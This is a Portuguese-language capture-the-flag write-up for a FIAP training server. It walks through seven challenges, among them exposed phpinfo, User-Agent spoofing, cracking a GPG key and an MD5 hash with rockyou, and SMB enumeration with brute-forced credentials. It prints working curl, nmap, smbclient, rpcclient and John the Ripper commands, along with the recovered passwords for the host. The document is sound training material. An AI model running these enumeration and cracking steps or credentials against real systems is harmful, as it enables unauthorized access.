# Relatório de CTF — FIAP

**Alvo:** http://45.55.126.134/  
**Data:** 2026-05-24  
**Flags capturadas:** 7  

---

## Sumário Executivo

Este relatório documenta o processo completo de resolução dos desafios do CTF da FIAP no alvo `http://45.55.126.134/`. O servidor-alvo é uma aplicação Apache/2.4.62 (Debian) com diversas vulnerabilidades intencionalmente expostas para fins didáticos. Ao todo, foram identificados e explorados **7 desafios**, com todas as **7 flags capturadas**.

---

## Flags Capturadas

| # | Desafio | Flag | Técnica |
|---|---------|------|---------|
| 1 | Lorem Ipsum | `FIAP{cifra_de_cesar}` | Caesar Cipher (ROT-3) |
| 2 | Misconfiguration | `FIAP{PHP_INFO_CONFIG}` | phpinfo() exposto |
| 3 | Protegido | `FIAP{ofuscator}` | JS ofuscado + Base64 |
| 4 | Somente Dispositivos Autorizados | `FIAP{BLACKBERRY_AGENT}` | User-Agent spoofing |
| 5 | A Chave do Sucesso | `FIAP{GPG_FULL}` | GPG + John the Ripper |
| 6 | Investigação | `FIAP{SMB_ON_2024}` | SMB enumeration + brute force |
| 7 | Exif Metadata | `FIAP{eaSy-Met4dados}` | XOR em metadados EXIF |

---

## Reconhecimento Inicial

### Tecnologias identificadas
- **Web server:** Apache/2.4.62 (Debian)
- **Linguagem:** PHP
- **FTP:** ProFTPD (porta 21)
- **SSH:** porta 22 (somente autenticação por chave pública)
- **SMB/Samba:** portas 139 e 445
- **Directory listing** habilitado em múltiplos diretórios

### Funcionários identificados — OSINT via `/team.html` e `/about.html`
Todos os nomes remetem ao universo da série **Breaking Bad**:

| Nome | Cargo |
|------|-------|
| Walter White | CEO |
| Sarah Johnson | Product Manager |
| William Anderson | CTO |
| Amanda Jepson | Accountant |
| Niall Katz | Marketing |
| Demi Lewis | Financing |
| Saul Goodman | CEO & Founder (testimonials) |

### Estrutura de diretórios mapeada
```
http://45.55.126.134/
├── assets/img/portfolio/    ← imagens com metadados suspeitos
├── backups/                 ← pessoal.txt com dados de funcionário
├── forms/                   ← chave GPG + mensagem cifrada
├── intranet/                ← restrita por User-Agent
│   └── backups/agent.inc    ← dica do User-Agent correto
├── js/js                    ← JavaScript ofuscado com flag
└── info.php                 ← phpinfo() exposto
```

---

## Desafio 1 — Lorem Ipsum

**Flag:** `FIAP{cifra_de_cesar}`

### Vulnerabilidade
Esteganografia textual com cifra de César embutida no texto Lorem Ipsum da página `/contact.html`.

### Passo a passo

1. Comparar o trecho Lorem Ipsum de `/contact.html` com as demais páginas do site.

2. **Texto nas outras páginas:**
   ```
   ...multos aute sint...
   ```

3. **Texto em `/contact.html` (diferente):**
   ```
   ...multos d iodj hk fliud_gh_fhvdu sint...
   ```

4. Identificar que o trecho `d iodj hk fliud_gh_fhvdu` está cifrado com ROT-3 (Caesar shift -3).

5. Decodificar:
   ```
   d iodj hk fliud_gh_fhvdu  →  a flag eh cifra_de_cesar
   ```

6. A mensagem decodificada revela qual é a flag: `cifra_de_cesar`.

---

## Desafio 2 — Misconfiguration

**Flag:** `FIAP{PHP_INFO_CONFIG}`

### Vulnerabilidade
Arquivo `phpinfo()` exposto publicamente, revelando configurações internas do servidor e a flag em comentário HTML.

### Passo a passo

1. Tentar URL comum de debug: `http://45.55.126.134/info.php`

2. O servidor retorna HTTP 200 com a saída completa de `phpinfo()`.

3. Buscar pela flag no código-fonte da página:
   ```bash
   curl -s http://45.55.126.134/info.php | grep -i 'FIAP'
   ```

4. Flag encontrada em comentário HTML:
   ```html
   <!-- FIAP{PHP_INFO_CONFIG}-->
   ```

### Por que é uma misconfiguration
`phpinfo()` expõe versão do PHP, módulos carregados, variáveis de ambiente e caminhos internos do servidor. Nunca deve estar acessível em produção — comumente esquecido após sessões de debugging.

---

## Desafio 3 — Protegido

**Flag:** `FIAP{ofuscator}`

### Vulnerabilidade
JavaScript ofuscado com strings Base64 que, concatenadas e decodificadas, revelam a flag.

### Passo a passo

1. No código-fonte de `/index.html` (linha 30), encontrar comentário suspeito:
   ```html
   <!--</js>-->
   ```

2. Acessar `/js/` (directory listing habilitado) e encontrar o arquivo `js` (sem extensão).

3. O arquivo contém JavaScript ofuscado com um `alert()` construído por concatenação de strings Base64:
   ```
   "RklBUHtvZn" + "VzY2F0b3J9"
   ```

4. Concatenar e decodificar Base64:
   ```bash
   echo "RklBUHtvZnVzY2F0b3J9" | base64 -d
   # Output: FIAP{ofuscator}
   ```

---

## Desafio 4 — Somente Dispositivos Autorizados

**Flag:** `FIAP{BLACKBERRY_AGENT}`

### Vulnerabilidade
Controle de acesso baseado em User-Agent — a intranet só responde a dispositivos BlackBerry. A dica foi encontrada via directory listing.

### Passo a passo

1. Acessar `http://45.55.126.134/intranet/` com navegador comum.
   - Resposta: `"Navegador não suportado !!!"`

2. Enumerar subdiretórios da intranet:
   ```bash
   nmap --script http-enum --script-args http-enum.basepath=/intranet/ 45.55.126.134
   ```
   - Encontrado: `/intranet/backups/`

3. Acessar `http://45.55.126.134/intranet/backups/` (directory listing ativo) e baixar `agent.inc`.

4. Conteúdo do `agent.inc`:
   ```
   Página otimizada somente para dispositivos BlackBerry.
   ```

5. Fazer requisição com User-Agent `BlackBerry`:
   ```bash
   curl -s http://45.55.126.134/intranet/ -A "BlackBerry"
   # Output: FIAP{BLACKBERRY_AGENT}
   ```

---

## Desafio 5 — A Chave do Sucesso

**Flag:** `FIAP{GPG_FULL}`

### Vulnerabilidade
Directory listing expõe chave privada GPG e mensagem cifrada. A senha da chave estava codificada em MD5 no próprio nome do arquivo.

### Passo a passo

1. Acessar `http://45.55.126.134/forms/` (directory listing habilitado).

2. Arquivos encontrados:
   - `ctfon(2ac9cb7dc02b3c0083eb70898e549b63)key.asc` — chave privada GPG
   - `secreto.asc` — mensagem cifrada com GPG

3. Observar que o nome do arquivo contém um hash MD5: `2ac9cb7dc02b3c0083eb70898e549b63`.

4. Quebrar o MD5 com a wordlist `rockyou.txt`:
   ```python
   import hashlib
   target = "2ac9cb7dc02b3c0083eb70898e549b63"
   with open("/tmp/rockyou.txt", "rb") as f:
       for line in f:
           if hashlib.md5(line.strip()).hexdigest() == target:
               print(line.strip())  # b'Password1'
               break
   ```
   **Resultado: `Password1`**

5. Confirmar com John the Ripper:
   ```bash
   gpg2john ctfon_key.asc > gpg_hash.txt
   john --wordlist=/usr/share/wordlists/rockyou.txt gpg_hash.txt
   # Resultado: Password1  (ctfon)
   ```

6. Importar a chave e descriptografar a mensagem:
   ```bash
   export GNUPGHOME=/tmp/gnupg_ctf
   gpg --homedir $GNUPGHOME --import ctfon_key.asc

   gpg --homedir $GNUPGHOME \
       --pinentry-mode loopback \
       --batch \
       --passphrase "Password1" \
       --decrypt secreto.asc
   # Output: FIAP{GPG_FULL}
   ```

### Detalhes da chave GPG
| Campo | Valor |
|-------|-------|
| UID | `ctfon <ctffake@fake>` |
| Tipo | RSA 4096 bits |
| ID | `83F731E2C69166EF` |
| Senha | `Password1` |

---

## Desafio 6 — Investigação

**Flag:** `FIAP{SMB_ON_2024}`

### Vulnerabilidade
Serviço Samba exposto com credenciais fracas e arquivo de flag oculto dentro de um share.

### Passo a passo

1. Scan completo de portas revela Samba nas portas 139 e 445.

2. Enumerar shares disponíveis:
   ```bash
   smbclient -L //45.55.126.134/ -N
   # Share encontrado: opteron
   ```

3. Enumerar usuários via RPC:
   ```bash
   rpcclient -U "" -N 45.55.126.134 -c "enumdomusers"
   # Usuário encontrado: opteron (RID 1000)
   ```

4. Brute-force de senha com `rockyou.txt`:
   - **Resultado: senha = `sayang`**

5. Conectar ao share e baixar a flag:
   ```bash
   smbclient //45.55.126.134/opteron -U 'opteron%sayang' -c 'get .flag /tmp/flag.txt'
   cat /tmp/flag.txt
   # Output: FIAP{SMB_ON_2024}
   ```

### Credenciais SMB
| Campo | Valor |
|-------|-------|
| Host | 45.55.126.134 |
| Portas | 139, 445 |
| Usuário | `opteron` |
| Senha | `sayang` |
| Share | `opteron` |
| Arquivo | `.flag` (oculto, 18 bytes) |

---

## Desafio 7 — Exif Metadata

**Flag:** `FIAP{eaSy-Met4dados}`

### Vulnerabilidade
Metadados EXIF de uma imagem contêm dados cifrados com XOR. A chave está no próprio campo `Headline` da imagem.

### Passo a passo

1. Listar imagens em `http://45.55.126.134/assets/img/portfolio/` via directory listing.

2. Identificar que `portfolio-3.jpg` tem data de modificação diferente:
   - Outras imagens: `2024-02-27`
   - `portfolio-3.jpg`: `2024-02-29` ← suspeito

3. Baixar e inspecionar os metadados EXIF:
   ```bash
   wget http://45.55.126.134/assets/img/portfolio/portfolio-3.jpg -O /tmp/portfolio-3.jpg
   exiftool /tmp/portfolio-3.jpg
   ```

4. Campos EXIF relevantes:
   - **Headline:** `ctfon` ← chave XOR
   - **Scene:** `25 3D 27 3F 15 06 15 35 16 43 2E 11 12 5B 0A 02 10 09 1C 13`

5. Aplicar XOR do campo `Scene` com a chave `ctfon`:
   ```python
   scene = [0x25,0x3D,0x27,0x3F,0x15,0x06,0x15,0x35,0x16,0x43,
            0x2E,0x11,0x12,0x5B,0x0A,0x02,0x10,0x09,0x1C,0x13]
   key = b'ctfon'
   result = ''.join(chr(b ^ key[i % 5]) for i, b in enumerate(scene))
   print(result)  # FIAP{eaSy-Met4dados}
   ```

> A chave correta era o valor do campo `Headline` da própria imagem, não a string `FIAP`.

---

## Ferramentas Utilizadas

| Ferramenta | Uso |
|------------|-----|
| `curl` | Requisições HTTP com User-Agent personalizado |
| `nmap` | Scan de portas e enumeração de diretórios HTTP |
| `exiftool` | Leitura de metadados EXIF |
| `gpg` / `gpg2john` | Importação e decriptografia de chaves GPG |
| `john` (John the Ripper) | Quebra de senha da chave GPG |
| `smbclient` / `rpcclient` | Enumeração e acesso a shares SMB |
| `python3` | Scripts para XOR, crack MD5, decode Base64 |
| `rockyou.txt` | Wordlist para brute-force (14M senhas) |

---

## Conclusão

O servidor `45.55.126.134` apresentou múltiplas vulnerabilidades exploráveis:

- **Directory listing** habilitado em `/assets/`, `/forms/`, `/backups/`, `/intranet/backups/` — expôs chaves criptográficas, mensagens cifradas e dados pessoais.
- **phpinfo() exposto** em produção — revelou configurações internas e a flag diretamente.
- **Controle de acesso por User-Agent** — mecanismo trivialmente contornável com qualquer cliente HTTP.
- **Credenciais fracas** — senha `Password1` encontrada em wordlist pública; `sayang` via brute-force SMB.
- **Metadados EXIF** com dados cifrados — informação sensível embutida em imagem pública.
- **JavaScript ofuscado sem proteção real** — Base64 é encoding, não criptografia.

**Total: 7 flags capturadas — 700 pontos.**
